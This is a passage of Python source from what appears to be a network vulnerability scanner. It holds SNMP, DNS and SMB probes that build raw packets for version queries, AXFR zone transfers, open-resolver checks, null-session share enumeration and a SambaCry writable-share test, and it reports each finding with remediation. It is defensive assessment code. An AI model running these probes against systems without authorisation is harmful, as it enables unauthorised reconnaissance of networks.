      for resp_oid, resp_val in _walk("1.3.6.1.2.1.1"):
        base = ".".join(resp_oid.split(".")[:8])
        name = self._SYSTEM_OID_NAMES.get(base)
        if name:
          system[name] = resp_val

      sys_descr = system.get("sysDescr", "")
      if sys_descr:
        self._emit_metadata("os_claims", f"snmp:{port}", sys_descr)
        if self._is_ics_indicator(sys_descr):
          walk_findings.append(Finding(
            severity=Severity.MEDIUM,
            cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
            title="SNMP exposes ICS/SCADA device identity",
            description=f"sysDescr contains ICS keywords: {sys_descr[:120]}",
            evidence=f"sysDescr={sys_descr[:120]}",
            remediation="Isolate ICS devices from general network; restrict SNMP access.",
            confidence="firm",
          ))

      # Walk ipAddrTable for interface IPs
      for resp_oid, resp_val in _walk("1.3.6.1.2.1.4.20.1.1"):
        try:
          addr = _ipaddress.ip_address(resp_val)
        except (ValueError, TypeError):
          continue
        if addr.is_private:
          self._emit_metadata("internal_ips", {"ip": str(addr), "source": f"snmp_interface:{port}"})
          walk_findings.append(Finding(
            severity=Severity.MEDIUM,
            cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
            title=f"SNMP leaks internal IP address {title_value(self, addr)}",
            description="Interface IP from ipAddrTable is RFC1918, revealing internal topology.",
            evidence=f"ipAddrEntry={resp_val}",
            remediation="Restrict SNMP read access; filter sensitive MIBs.",
            confidence="certain",
          ))
    except Exception:
      pass
    finally:
      if sock is not None:
        sock.close()
    if not system and not walk_findings:
      return None
    return {"system": system, "findings": walk_findings}

  # version.bind answer -> cve_db product key. First match wins; the plain
  # BIND shape (`9.18.24-S1`, `9.10.3-P4-Debian`, `BIND 9.16.1`) comes last.
  _DNS_PRODUCT_PATTERNS = [
    (_re.compile(r'dnsmasq[-/\s]*(\d+\.\d+(?:\.\d+)*)', _re.IGNORECASE), "dnsmasq"),
    (_re.compile(r'(?:pdns|powerdns)[^\d]*(\d+\.\d+(?:\.\d+)*)', _re.IGNORECASE), "powerdns"),
    (_re.compile(r'unbound[-/\s]*(\d+\.\d+(?:\.\d+)*)', _re.IGNORECASE), "unbound"),
    (_re.compile(r'^\s*(?:BIND\s+)?(9\.\d+(?:\.\d+)*(?:-[SP]\d+)?)', _re.IGNORECASE), "bind"),
  ]

  def _dns_identify_product(self, txt):
    """Map a version.bind answer to ``(product, version)``, or ``(None, None)``.

    Only a BIND-shaped answer yields ``bind``; the BIND edition tag (`-S1`) and
    patch level (`-P4`) are kept because they are different builds.
    """
    for pattern, product in self._DNS_PRODUCT_PATTERNS:
      m = pattern.search(txt)
      if m:
        return product, m.group(1)
    return None, None

  @register_probe(
    display_name="DNS service detection",
    description=(
      "DNS server fingerprint, version.bind / hostname.bind / "
      "id.server CHAOS-class queries, AXFR zone-transfer attempt "
      "with SOA-based zone discovery. Runs CVE checks for BIND."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(200, 538),
    default_owasp=("A05:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
  )
  def _service_info_dns(self, target, port):  # default port: 53
    """
    Query CHAOS TXT version.bind to detect DNS version disclosure.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    findings = []
    raw = {"banner": None, "dns_version": None}
    sock = None
    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
      sock.settimeout(self._target_timeout(2))
      tid = random.randint(0, 0xffff)
      header = struct.pack('>HHHHHH', tid, 0x0100, 1, 0, 0, 0)
      qname = b'\x07version\x04bind\x00'
      question = struct.pack('>HH', 16, 3)
      packet = header + qname + question
      sock.sendto(packet, (target, port))
      data, _ = sock.recvfrom(512)

      # Parse CHAOS TXT response
      parsed = False
      if len(data) >= 12 and struct.unpack('>H', data[:2])[0] == tid:
        ancount = struct.unpack('>H', data[6:8])[0]
        if ancount:
          idx = 12 + len(qname) + 4
          if idx < len(data):
            if data[idx] & 0xc0 == 0xc0:
              idx += 2
            else:
              while idx < len(data) and data[idx] != 0:
                idx += data[idx] + 1
              idx += 1
            idx += 8
            if idx + 2 <= len(data):
              rdlength = struct.unpack('>H', data[idx:idx+2])[0]
              idx += 2
              if idx < len(data):
                txt_length = data[idx]
                txt = data[idx+1:idx+1+txt_length].decode('utf-8', errors='ignore')
                if txt:
                  raw["dns_version"] = txt
                  raw["banner"] = f"DNS version: {txt}"
                  _dns_product, _dns_version = self._dns_identify_product(txt)
                  findings.append(Finding(
                    severity=Severity.LOW,
                    cvss_vector=V.INFO_DISCLOSURE_LOW,
                    title=f"DNS version disclosure: {title_value(self, txt)}",
                    description=f"CHAOS TXT version.bind query reveals DNS software version.",
                    evidence=f"version.bind TXT: {txt}",
                    remediation="Disable version.bind responses in the DNS server configuration.",
                    owasp_id="A05:2021",
                    cwe_id="CWE-200",
                    confidence="certain",
                    product=_dns_product or "",
                    version=_dns_version or "",
                  ))
                  parsed = True
                  # CVE check — only for the product the answer names. Any
                  # server answers version.bind; dnsmasq, PowerDNS and Unbound
                  # must not be matched against BIND CVEs.
                  if _dns_product and _dns_version:
                    findings += check_cves(_dns_product, _dns_version)

      # Fallback: check raw data for version keywords
      if not parsed:
        readable = ''.join(chr(b) if 32 <= b < 127 else '.' for b in data)
        if 'bind' in readable.lower() or 'version' in readable.lower():
          raw["banner"] = readable.strip()[:80]
          findings.append(Finding(
            severity=Severity.LOW,
            cvss_vector=V.INFO_DISCLOSURE_LOW,
            title="DNS version disclosure via CHAOS TXT",
            description=f"CHAOS TXT response on {target}:{port} contains version keywords.",
            evidence="The CHAOS-class TXT response contains version keywords.",
            remediation="Disable version.bind responses in the DNS server configuration.",
            owasp_id="A05:2021",
            cwe_id="CWE-200",
            confidence="firm",
          ))
        else:
          raw["banner"] = "DNS service responding"
          findings.append(Finding(
            severity=Severity.INFO,
            title="DNS CHAOS TXT query did not disclose version",
            description=f"DNS on {target}:{port} responded but did not reveal version.",
            confidence="firm",
          ))
    except socket.timeout:
      return probe_error(target, port, "DNS", Exception("CHAOS query timed out"))
    except Exception as e:
      return probe_error(target, port, "DNS", e)
    finally:
      if sock is not None:
        sock.close()

    # RM-164: AXFR (guessed zones) and the open-recursion query (an external name) are held under roe_strict
    # until the RoE owner rules.
    if getattr(self, "roe_strict", False):
      raw["roe_strict_held"] = ["axfr", "open_recursion"]
      return probe_result(raw_data=raw, findings=findings)

    # --- DNS zone transfer (AXFR) test ---
    axfr_findings = self._dns_test_axfr(target, port, raw=raw)
    findings += axfr_findings

    # --- Open recursive resolver test ---
    resolver_finding = self._dns_test_open_resolver(target, port, raw=raw)
    if resolver_finding:
      findings.append(resolver_finding)

    return probe_result(raw_data=raw, findings=findings)

  def _dns_discover_zones(self, target, port):
    """Discover zone names the DNS server is authoritative for.

    Strategy: send SOA queries for a set of candidate domains and check
    for authoritative (AA-flag) responses.  This is far more reliable than
    reverse-DNS guessing when the target serves non-obvious zones.

    Returns list of domain strings (may be empty).
    """
    candidates = set()

    # 1. Reverse DNS of target → extract domain. RM-165: never for a hostname under a transport policy (a
    # pinned name must not reach DNS; `gethostbyaddr` resolves a name forward first).
    try:
      import socket as _socket
      from ..transport_guard import may_ask_dns
      if not may_ask_dns(target):
        raise LookupError("pinned or policy-bound name")
      hostname, _, _ = _socket.gethostbyaddr(target)
      parts = hostname.split(".")
      if len(parts) >= 2:
        candidates.add(".".join(parts[-2:]))
      if len(parts) >= 3:
        candidates.add(".".join(parts[-3:]))
    except Exception:
      pass

    # 2. Common pentest / CTF domains
    candidates.update(["vulhub.org", "example.com", "test.local"])

    # 3. Probe each candidate with a SOA query — keep only authoritative hits
    authoritative = []
    for domain in list(candidates):
      try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(self._target_timeout(2))
        tid = random.randint(0, 0xffff)
        header = struct.pack('>HHHHHH', tid, 0x0100, 1, 0, 0, 0)
        qname = b""
        for label in domain.split("."):
          qname += bytes([len(label)]) + label.encode()
        qname += b"\x00"
        question = struct.pack('>HH', 6, 1)  # QTYPE=SOA, QCLASS=IN
        sock.sendto(header + qname + question, (target, port))
        data, _ = sock.recvfrom(512)
        sock.close()
        if len(data) >= 12 and struct.unpack('>H', data[:2])[0] == tid:
          flags = struct.unpack('>H', data[2:4])[0]
          aa = (flags >> 10) & 1   # Authoritative Answer
          rcode = flags & 0x0F
          ancount = struct.unpack('>H', data[6:8])[0]
          if aa and rcode == 0 and ancount > 0:
            authoritative.append(domain)
      except Exception:
        pass

    # Return authoritative zones first, then remaining candidates as fallback
    seen = set(authoritative)
    result = list(authoritative)
    for d in candidates:
      if d not in seen:
        result.append(d)
    return result

  def _dns_test_axfr(self, target, port, raw=None):
    """Attempt DNS zone transfer (AXFR) via TCP.

    Uses SOA-based zone discovery to find authoritative zones before
    attempting AXFR, falling back to reverse DNS and common domains.

    Returns list of findings.
    """
    findings = []

    test_domains = self._dns_discover_zones(target, port)

    for domain in test_domains[:4]:  # Test at most 4 domains
      try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(self._target_timeout(3))
        sock.connect((target, port))

        # Build AXFR query
        tid = random.randint(0, 0xffff)
        header = struct.pack('>HHHHHH', tid, 0x0100, 1, 0, 0, 0)
        # Encode domain name
        qname = b""
        for label in domain.split("."):
          qname += bytes([len(label)]) + label.encode()
        qname += b"\x00"
        # QTYPE=252 (AXFR), QCLASS=1 (IN)
        question = struct.pack('>HH', 252, 1)
        dns_query = header + qname + question
        # TCP DNS: 2-byte length prefix
        sock.sendall(struct.pack(">H", len(dns_query)) + dns_query)

        # Read response
        resp_len_bytes = sock.recv(2)
        if len(resp_len_bytes) < 2:
          sock.close()
          continue
        resp_len = struct.unpack(">H", resp_len_bytes)[0]
        resp_data = b""
        while len(resp_data) < resp_len:
          chunk = sock.recv(resp_len - len(resp_data))
          if not chunk:
            break
          resp_data += chunk
        sock.close()

        # Parse: check if we got answers (ancount > 0) and no error (rcode = 0)
        if len(resp_data) >= 12:
          resp_tid = struct.unpack(">H", resp_data[0:2])[0]
          flags = struct.unpack(">H", resp_data[2:4])[0]
          rcode = flags & 0x0F
          ancount = struct.unpack(">H", resp_data[6:8])[0]

          if resp_tid == tid and rcode == 0 and ancount > 0:
            findings.append(Finding(
              severity=Severity.HIGH,
              cvss_vector=V.SENSITIVE_DATA_EXPOSED,
              title=f"DNS zone transfer (AXFR) allowed for {title_value(self, domain)}",
              description=f"DNS on {target}:{port} permits zone transfers for '{domain}'. "
                          "This leaks all DNS records — hostnames, IPs, mail servers, internal infrastructure.",
              evidence=f"The AXFR query returned the full record set for {domain}.",
              remediation="Restrict zone transfers to authorized secondary nameservers only (allow-transfer).",
              owasp_id="A01:2021",
              cwe_id="CWE-200",
              confidence="certain",
            ))
            if raw is not None:
              # The record count moved out of `evidence` (volatile in the dedup
              # key) and belongs here — deleting it entirely lost the fact.
              raw.setdefault("axfr_record_counts", {})[domain] = ancount
            break  # One confirmed AXFR is enough
      except Exception:
        continue

    return findings

  def _dns_test_open_resolver(self, target, port, raw=None):
    """Test if DNS server acts as an open recursive resolver.

    Returns Finding or None.
    """
    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
      sock.settimeout(self._target_timeout(2))
      tid = random.randint(0, 0xffff)
      # Standard recursive query for example.com A record
      header = struct.pack('>HHHHHH', tid, 0x0100, 1, 0, 0, 0)  # RD=1
      qname = b'\x07example\x03com\x00'
      question = struct.pack('>HH', 1, 1)  # QTYPE=A, QCLASS=IN
      packet = header + qname + question
      sock.sendto(packet, (target, port))
      data, _ = sock.recvfrom(512)
      sock.close()

      if len(data) >= 12 and struct.unpack('>H', data[:2])[0] == tid:
        flags = struct.unpack('>H', data[2:4])[0]
        qr = (flags >> 15) & 1
        rcode = flags & 0x0F
        ancount = struct.unpack('>H', data[6:8])[0]
        ra = (flags >> 7) & 1  # Recursion Available

        if qr == 1 and rcode == 0 and ancount > 0 and ra == 1:
          if raw is not None:
            raw["resolver_answer_count"] = ancount
          return Finding(
            severity=Severity.MEDIUM,
            cvss_vector=V.OPEN_RESOLVER,
            title="DNS open recursive resolver detected",
            description=f"DNS on {target}:{port} recursively resolves queries for external domains. "
                        "Open resolvers can be abused for DNS amplification DDoS attacks.",
            evidence="A recursive query for an external domain was answered with the RA flag set.",
            remediation="Restrict recursive queries to authorized clients only (allow-recursion).",
            owasp_id="A05:2021",
            cwe_id="CWE-406",
            confidence="certain",
          )
    except Exception:
      pass
    return None

  @register_probe(
    display_name="SMB service detection",
    description=(
      "SMB protocol negotiation, version detection, share "
      "enumeration via null session. Detects SMBv1, MS17-010 "
      "surface, anonymous shares, and CVE-2017-7494 (Samba)."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(287, 200, 326),
    default_owasp=("A02:2021", "A05:2021", "A07:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _service_info_smb(self, target, port):  # default port: 445
    """
    Probe SMB services: dialect negotiation, version extraction, CVE matching,
    null session test, and security flag analysis.

    Checks performed:

    1. SMB negotiate — determine supported dialect (SMBv1/v2/v3).
    2. Version extraction — parse Samba/Windows version from NativeOS/NativeLanMan.
    3. Security flags — check signing requirements.
    4. Null session — attempt anonymous IPC$ access.
    5. CVE matching — run check_cves on extracted Samba version.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    findings = []
    raw = {
      "banner": None, "dialect": None, "server_os": None,
      "server_domain": None, "samba_version": None,
      "signing_required": None, "smbv1_supported": False,
    }

    # --- 1. SMBv1 Negotiate ---
    # Build a proper SMBv1 Negotiate Protocol Request with NT LM 0.12 dialect
    dialects = b"\x02NT LM 0.12\x00\x02SMB 2.002\x00\x02SMB 2.???\x00"
    smb_header = bytearray(32)
    smb_header[0:4] = b"\xffSMB"  # Protocol ID
    smb_header[4] = 0x72          # Command: Negotiate
    # Flags: 0x18 (case-sensitive, canonicalized paths)
    smb_header[13] = 0x18
    # Flags2: unicode + NT status + long names
    struct.pack_into("<H", smb_header, 14, 0xC803)
    # Word count = 0, byte count = len(dialects)
    smb_body = struct.pack("<BH", 0, len(dialects)) + dialects
    smb_payload = bytes(smb_header) + smb_body
    # NetBIOS session header: type=0x00, length=len(smb_payload)
    netbios_header = struct.pack(">I", len(smb_payload))
    netbios_header = b"\x00" + netbios_header[1:]  # force type=0

    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      sock.settimeout(self._target_timeout(4))
      sock.connect((target, port))
      sock.sendall(netbios_header + smb_payload)

      # Read NetBIOS header (4 bytes) + full response
      resp_hdr = self._smb_recv_exact(sock, 4)
      if not resp_hdr:
        sock.close()
        findings.append(Finding(
          severity=Severity.INFO,
          title="SMB port open but no negotiation response",
          description=f"Port {port} is open but SMB did not respond to negotiation.",
          confidence="tentative",
        ))
        return probe_result(raw_data=raw, findings=findings)

      resp_len = struct.unpack(">I", b"\x00" + resp_hdr[1:4])[0]
      resp_data = self._smb_recv_exact(sock, min(resp_len, 4096))
      sock.close()

      if not resp_data or len(resp_data) < 36:
        raw["banner"] = "SMB response too short"
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
          title="SMB service responded to negotiation probe",
          description=f"SMB on {target}:{port} accepts negotiation requests.",
          evidence=f"Response: {(resp_data or b'').hex()[:48]}",
          remediation="Restrict SMB access to trusted networks; disable SMBv1.",
          owasp_id="A01:2021",
          cwe_id="CWE-284",
          confidence="certain",
        ))
        return probe_result(raw_data=raw, findings=findings)

      # Check if SMBv1 or SMBv2 response
      protocol_id = resp_data[0:4]

      if protocol_id == b"\xffSMB":
        # --- SMBv1 response ---
        raw["smbv1_supported"] = True
        raw["banner"] = "SMBv1 negotiation response received"

        # Parse negotiate response body (after 32-byte header)
        if len(resp_data) >= 37:
          word_count = resp_data[32]
          if word_count >= 17 and len(resp_data) >= 32 + 1 + 34:
            words_start = 33
            dialect_idx = struct.unpack_from("<H", resp_data, words_start)[0]
            security_mode = resp_data[words_start + 2]
            raw["signing_required"] = bool(security_mode & 0x08)
            raw["dialect"] = "NT LM 0.12" if dialect_idx == 0 else f"dialect_{dialect_idx}"

            # Byte data after word parameters (17 words = 34 bytes)
            byte_offset = words_start + 2 + (word_count * 2)
            if byte_offset + 2 <= len(resp_data):
              byte_count = struct.unpack_from("<H", resp_data, byte_offset)[0]
              blob = resp_data[byte_offset + 2:]

              # After security blob: OemDomainName\x00\x00ServerName\x00\x00 (unicode)
              # The security blob length is in word 11 (22 bytes from words_start+2)
              if word_count >= 17 and len(resp_data) >= words_start + 2 + 22 + 2:
                sec_blob_len = struct.unpack_from("<H", resp_data, words_start + 2 + 22)[0]
                after_blob = blob[sec_blob_len:]
                # Try to extract unicode strings (OemDomainName, ServerName)
                try:
                  str_data = after_blob.decode("utf-16-le", errors="ignore")
                  parts = str_data.split("\x00")
                  parts = [p for p in parts if p]
                  if len(parts) >= 1:
                    raw["server_domain"] = parts[0]
                  if len(parts) >= 2:
                    raw["server_name"] = parts[1]
                except Exception:
                  pass

        # SMBv1 is a security concern
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.WEAK_TRANSPORT,
          title="SMBv1 protocol supported (legacy, attack surface for MS17-010)",
          description=f"SMB on {target}:{port} supports SMBv1, which is vulnerable to "
                      "EternalBlue (MS17-010) and other SMBv1-specific attacks.",
          evidence=f"Negotiated dialect: {raw['dialect']}, SMBv1 response received.",
          remediation="Disable SMBv1 on the server (e.g., 'server min protocol = SMB2' in smb.conf).",
          owasp_id="A06:2021",
          cwe_id="CWE-757",
          confidence="certain",
        ))

      elif protocol_id == b"\xfeSMB":
        # --- SMBv2/3 response ---
        raw["banner"] = "SMBv2 negotiation response received"
        if len(resp_data) >= 72:
          smb2_dialect = struct.unpack_from("<H", resp_data, 68)[0]
          dialect_map = {0x0202: "SMB 2.0.2", 0x0210: "SMB 2.1",
                        0x0300: "SMB 3.0", 0x0302: "SMB 3.0.2", 0x0311: "SMB 3.1.1"}
          raw["dialect"] = dialect_map.get(smb2_dialect, f"0x{smb2_dialect:04x}")
          # Security mode: offset 70
          security_mode = struct.unpack_from("<H", resp_data, 70)[0]
          raw["signing_required"] = bool(security_mode & 0x02)
        ntlm = self._smb_ntlm_info(target, port) if self._auth_exchange_allowed() else ntlmssp.SKIPPED
        if ntlm:
          raw["ntlm"] = ntlm  # version and domain-joined flag only; Samba advertises a Windows version, so no OS claim
      else:
        raw["banner"] = f"Unknown SMB response: {protocol_id.hex()}"

      # --- Signing check ---
      if raw["signing_required"] is False:
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.NTLM_RELAY,
          title="SMB signing not required (relay attacks possible)",
          description=f"SMB on {target}:{port} does not require message signing, "
                      "allowing SMB relay / NTLM relay attacks.",
          evidence=f"Security mode flags indicate signing is not required.",
          remediation="Enable and require SMB signing on the server.",
          owasp_id="A07:2021",
          cwe_id="CWE-287",
          confidence="certain",
        ))

    except Exception as e:
      return probe_error(target, port, "SMB", e)

    # --- 2. Null session for Samba version extraction ---
    # RM-164: a null session is a credential submission; under `auth_only` none is attempted.
    guest_sessions = getattr(self, "_guest_sessions_allowed", lambda: True)()
    if not guest_sessions:
      raw["null_session"] = "skipped: credential_attempts auth_only"
    samba_version = self._smb_try_null_session(target, port) if guest_sessions else None
    if samba_version:
      raw["samba_version"] = samba_version
      raw["server_os"] = f"Samba {samba_version}"

      findings.append(Finding(
        severity=Severity.LOW,
        cvss_vector=V.INFO_DISCLOSURE_LOW,
        title=f"Samba version disclosed: {title_value(self, samba_version, 'version')}",
        description=f"Samba {samba_version} detected on {target}:{port}.",
        evidence=f"Samba version: {samba_version}",
        remediation="Hide Samba version string if possible.",
        cwe_id="CWE-200",
        confidence="certain",
      ))

      # CVE check
      findings += check_cves("samba", samba_version)

    # Share enumeration via null session
    shares = self._smb_enum_shares(target, port) if guest_sessions else []
    if shares:
      raw["shares"] = shares
      share_names = [s["name"] for s in shares]
      admin_shares = [s["name"] for s in shares if s["name"].upper() in ("ADMIN$", "C$", "D$", "E$")]

      if admin_shares:
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
          title=f"SMB admin shares listed via null session: {title_value(self, ', '.join(admin_shares))}",
          description="An anonymous session lists administrative shares; access to them was not tested.",
          evidence=f"Shares: {share_names}",
          remediation="Disable null session access; restrict admin shares.",
          owasp_id="A01:2021",
          cwe_id="CWE-200",
          confidence="certain",
        ))
      else:
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
          title="SMB null session share enumeration",
          description=f"Anonymous user can enumerate {len(shares)} available SMB shares.",
          evidence=f"Shares: {share_names}",
          remediation="Restrict anonymous share enumeration (RestrictNullSessAccess=1).",
          owasp_id="A01:2021",
          cwe_id="CWE-200",
          confidence="certain",
        ))

    # CVE-2017-7494: a share the anonymous session may write to is the precondition SambaCry needs.
    if shares and any("CVE-2017-7494" in (f.cve or ()) for f in findings):
      access, access_error = self._smb_share_access(target, port, shares)
      raw["share_access"] = {name: (f"0x{v:08x}" if isinstance(v, int) else v) for name, v in access.items()}
      if access_error:
        raw["share_access_error"] = access_error
        self.P(f"SMB share access check failed on {target}:{port}: {access_error}", color='y')
      writable = sorted(n for n, v in access.items() if isinstance(v, int) and v & self._SMB_WRITE_RIGHTS)
      if writable:
        findings.append(Finding(
          severity=Severity.CRITICAL,
          cvss_vector=V.UNAUTHENTICATED_READ_WRITE,
          title="CVE-2017-7494: Samba writable share (SambaCry precondition)",
          cve=("CVE-2017-7494",),
          **probe_cve_fields("CVE-2017-7494"),
          description=f"Samba {samba_version} is in the affected range and the anonymous session holds share-level "
                      "write access (Tree Connect MaximalAccess), the precondition for loading a shared library "
                      "through a share. No file was written to a disk share and no module was loaded.",
          evidence=f"Tree Connect MaximalAccess (share-level), write bits on: {writable}; Samba {samba_version}",
          remediation="Upgrade Samba to 4.6.4 or later; set 'nt pipe support = no'; "
                      "remove anonymous write access and mount shares noexec.",
          owasp_id="A06:2021",
          cwe_id="CWE-94",
          confidence="firm",
          confidence_reason="behaviour_confirmed",
        ))

    if not findings:
      findings.append(Finding(
        severity=Severity.MEDIUM,
        cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
        title="SMB service responded to negotiation probe",
        description=f"SMB on {target}:{port} accepts negotiation requests.",
        # Not volatile despite the name: `raw["banner"]` here is one of four
        # deterministic strings set at :846/:865/:915/:925, the last being the
        # 4-byte protocol id, which is constant per server. Keeping it is what
        # distinguishes SMBv1 from SMBv2 from unknown in the finding itself.
        evidence=f"Banner: {raw.get('banner', 'N/A')}",
        remediation="Restrict SMB access to trusted networks; disable SMBv1.",
        owasp_id="A01:2021",
        cwe_id="CWE-284",
        confidence="certain",
      ))

    if not shares and protocol_id == b"\xfeSMB":
      # The enumeration is SMBv1 only (RM-271 D72, no SMB2 client): say what was observed, not why.
      raw["shares_error"] = "SMB2 negotiated; no shares via SMB1"
      self.P(f"SMB share enumeration on {target}:{port}: {raw['shares_error']}", color='y')

    return probe_result(raw_data=raw, findings=findings)

  @staticmethod
  def _smb2_message(command, message_id, body):
    """A NetBIOS-framed SMB2 message: 64-byte header (no signature, no session) and `body`."""
    header = b"\xfeSMB" + struct.pack("<HHIHHIIQIIQ16s", 64, 0, 0, command, 31, 0, 0, message_id, 0, 0, 0, bytes(16))
    return struct.pack(">I", 64 + len(body)) + header + body

  def _smb_ntlm_info(self, target, port):
    """`ntlmssp.parse_challenge` of a new SMB2 connection's SESSION_SETUP carrying only an NTLM NEGOTIATE, else None.

    The server answers STATUS_MORE_PROCESSING_REQUIRED with its CHALLENGE; the connection is then closed, so no
    AUTHENTICATE message and no credential is ever sent.
    """
    deadline = self._deadline_in(self._target_timeout(6))
    negotiate = struct.pack("<HHHHI16sQH", 36, 1, 1, 0, 0, bytes(16), 0, 0x0202)  # one dialect: SMB 2.0.2
    blob = ntlmssp.spnego_init()
    setup = struct.pack("<HBBIIHHQ", 25, 0, 1, 0, 0, 88, len(blob), 0) + blob
    try:
      with self._tcp(target, port, 4) as sock:
        sock.sendall(self._smb2_message(0, 0, negotiate))
        if self._recv_by(sock, 4096, deadline)[4:8] != b"\xfeSMB":
          return None
        sock.sendall(self._smb2_message(1, 1, setup))
        return ntlmssp.parse_challenge(self._recv_by(sock, 4096, deadline))
    except Exception:  # best effort on top of a finished negotiation: any failure leaves the result without the build
      return None

  @staticmethod
  def _smb_recv_exact(sock, nbytes):
    """Receive exactly nbytes from socket, or None on failure."""
    buf = b""
    while len(buf) < nbytes:
      chunk = sock.recv(nbytes - len(buf))
      if not chunk:
        return None
      buf += chunk
    return buf

  @staticmethod
  def _smb_header(cmd, tid=0, uid=0):
    """32-byte SMB1 request header (MS-CIFS 2.2.3.1): Flags at byte 9, Flags2 at bytes 10-11, TID 24, UID 28.

    Flags2 0xC001 = Unicode, NT status codes, long names, no extended security: the null Session Setup
    below is the plain 13-word form.
    """
    hdr = bytearray(32)
    hdr[0:4] = b"\xffSMB"
    hdr[4] = cmd
    hdr[9] = 0x18
    struct.pack_into("<H", hdr, 10, 0xC001)
    struct.pack_into("<H", hdr, 24, tid)
    struct.pack_into("<H", hdr, 28, uid)
    return bytes(hdr)

  @staticmethod
  def _smb_null_session_request():
    """Session Setup AndX body for a null session, non-extended form (MS-CIFS 2.2.4.53.1): wc 13, 26 word bytes."""
    words = struct.pack("<BBBHHHHIHHII",
      13,        # word count
      0xFF,      # AndXCommand: no further
      0,         # AndXReserved
      0,         # AndXOffset
      65535,     # MaxBufferSize
      1,         # MaxMpxCount
      0,         # VcNumber
      0,         # SessionKey
      0,         # OEMPasswordLen
      0,         # UnicodePasswordLen
      0,         # Reserved
      0x000000D4,  # Capabilities, without CAP_EXTENDED_SECURITY
    )
    return words + struct.pack("<H", 1) + b"\x00"

  # FILE_WRITE_DATA | FILE_APPEND_DATA | GENERIC_ALL | GENERIC_WRITE (MS-SMB 2.2.4.7.2 access mask)
  _SMB_WRITE_RIGHTS = 0x00000002 | 0x00000004 | 0x10000000 | 0x40000000

  @staticmethod
  def _smb_tree_max_access(resp):
    """``(mask, None)`` from an extended Tree Connect AndX response, else ``(None, reason)``.

    The frame must be an SMB1 Tree Connect AndX (`\\xffSMB`, command 0x75): a stray or leftover frame is not
    parsed as a mask.
    """
    if len(resp) < 32 or resp[0:4] != b"\xffSMB" or resp[4] != 0x75:
      return None, "unexpected response frame"
    status = struct.unpack_from("<I", resp, 5)[0]
    if status != 0:
      return None, f"status 0x{status:08x}"
    if len(resp) < 47 or resp[32] != 7:
      return None, "short response"
    return struct.unpack_from("<I", resp, 39)[0], None

  def _smb_share_access(self, target, port, shares):
    """Maximal access rights the null session holds on each disk share, from Tree Connect AndX only.

    Read-only: negotiate, null Session Setup, one Tree Connect per share (extended response flag), no
    open, write or upload. Returns ``({share: mask or {"error": reason}}, error)``; ``error`` is None or the exception text,
    so a helper failure is not read as "no writable share".
    """
    access = {}
    sock = None
    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      sock.settimeout(self._target_timeout(4))
      sock.connect((target, port))

      def _exchange(cmd, words_and_bytes, tid=0, uid=0):
        payload = self._smb_header(cmd, tid, uid) + words_and_bytes
        sock.sendall(b"\x00" + struct.pack(">I", len(payload))[1:] + payload)
        resp_hdr = self._smb_recv_exact(sock, 4)
        if not resp_hdr:
          return None
        size = struct.unpack(">I", b"\x00" + resp_hdr[1:4])[0]
        if size > 65536:
          raise ValueError(f"SMB frame of {size} bytes exceeds the 65536 cap")  # unread bytes would desync
        return self._smb_recv_exact(sock, size)

      dialects = b"\x02NT LM 0.12\x00"
      neg = _exchange(0x72, struct.pack("<BH", 0, len(dialects)) + dialects)
      if not neg or len(neg) < 32:
        return access, "negotiate failed"
      sess = _exchange(0x73, self._smb_null_session_request())
      if not sess or len(sess) < 32 or struct.unpack_from("<I", sess, 5)[0] not in (0, 0xC0000016):
        return access, "null session refused"
      uid = struct.unpack_from("<H", sess, 28)[0]
      # only disk shares; IPC$, printers and admin shares are not a SambaCry upload path
      disk_shares = [s for s in shares if (s.get("type", 0) & 0xFF) == 0 and not s["name"].endswith("$")]
      for share in disk_shares[:16]:
        name = share["name"]
        path = f"\\\\{target}\\{name}".encode("utf-16-le") + b"\x00\x00"
        body = b"\x00" + path + b"?????\x00"
        # wct 4: AndXCommand, reserved, AndXOffset, Flags (0x0008 = extended response), PasswordLength
        words = struct.pack("<BBBHHH", 4, 0xFF, 0, 0, 0x0008, 1)
        resp = _exchange(0x75, words + struct.pack("<H", len(body)) + body, uid=uid)
        mask, reason = self._smb_tree_max_access(resp) if resp else (None, "no response")
        access[name] = mask if mask is not None else {"error": reason}
    except Exception as exc:
      return access, str(exc)
    finally:
      if sock is not None:
        try:
          sock.close()
        except Exception:
          pass
    return access, None

  def _smb_enum_shares(self, target, port):
    """Enumerate SMB shares via null session + IPC$ + srvsvc NetShareEnumAll.

    Performs the full SMBv1 protocol sequence:
      Negotiate -> Session Setup (null) -> Tree Connect IPC$ ->
      Open \\srvsvc pipe -> DCE/RPC Bind -> NetShareEnumAll -> parse results.
    Every reply is checked (SMB command, status, DCE/RPC packet type and length); the first bad
    one ends the run.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      SMB port (typically 445).

    Returns
    -------
    list[dict]
      Each dict has keys ``name`` (str), ``type`` (int), ``comment`` (str).
      Returns empty list on any failure.
    """
    sock = None
    try:
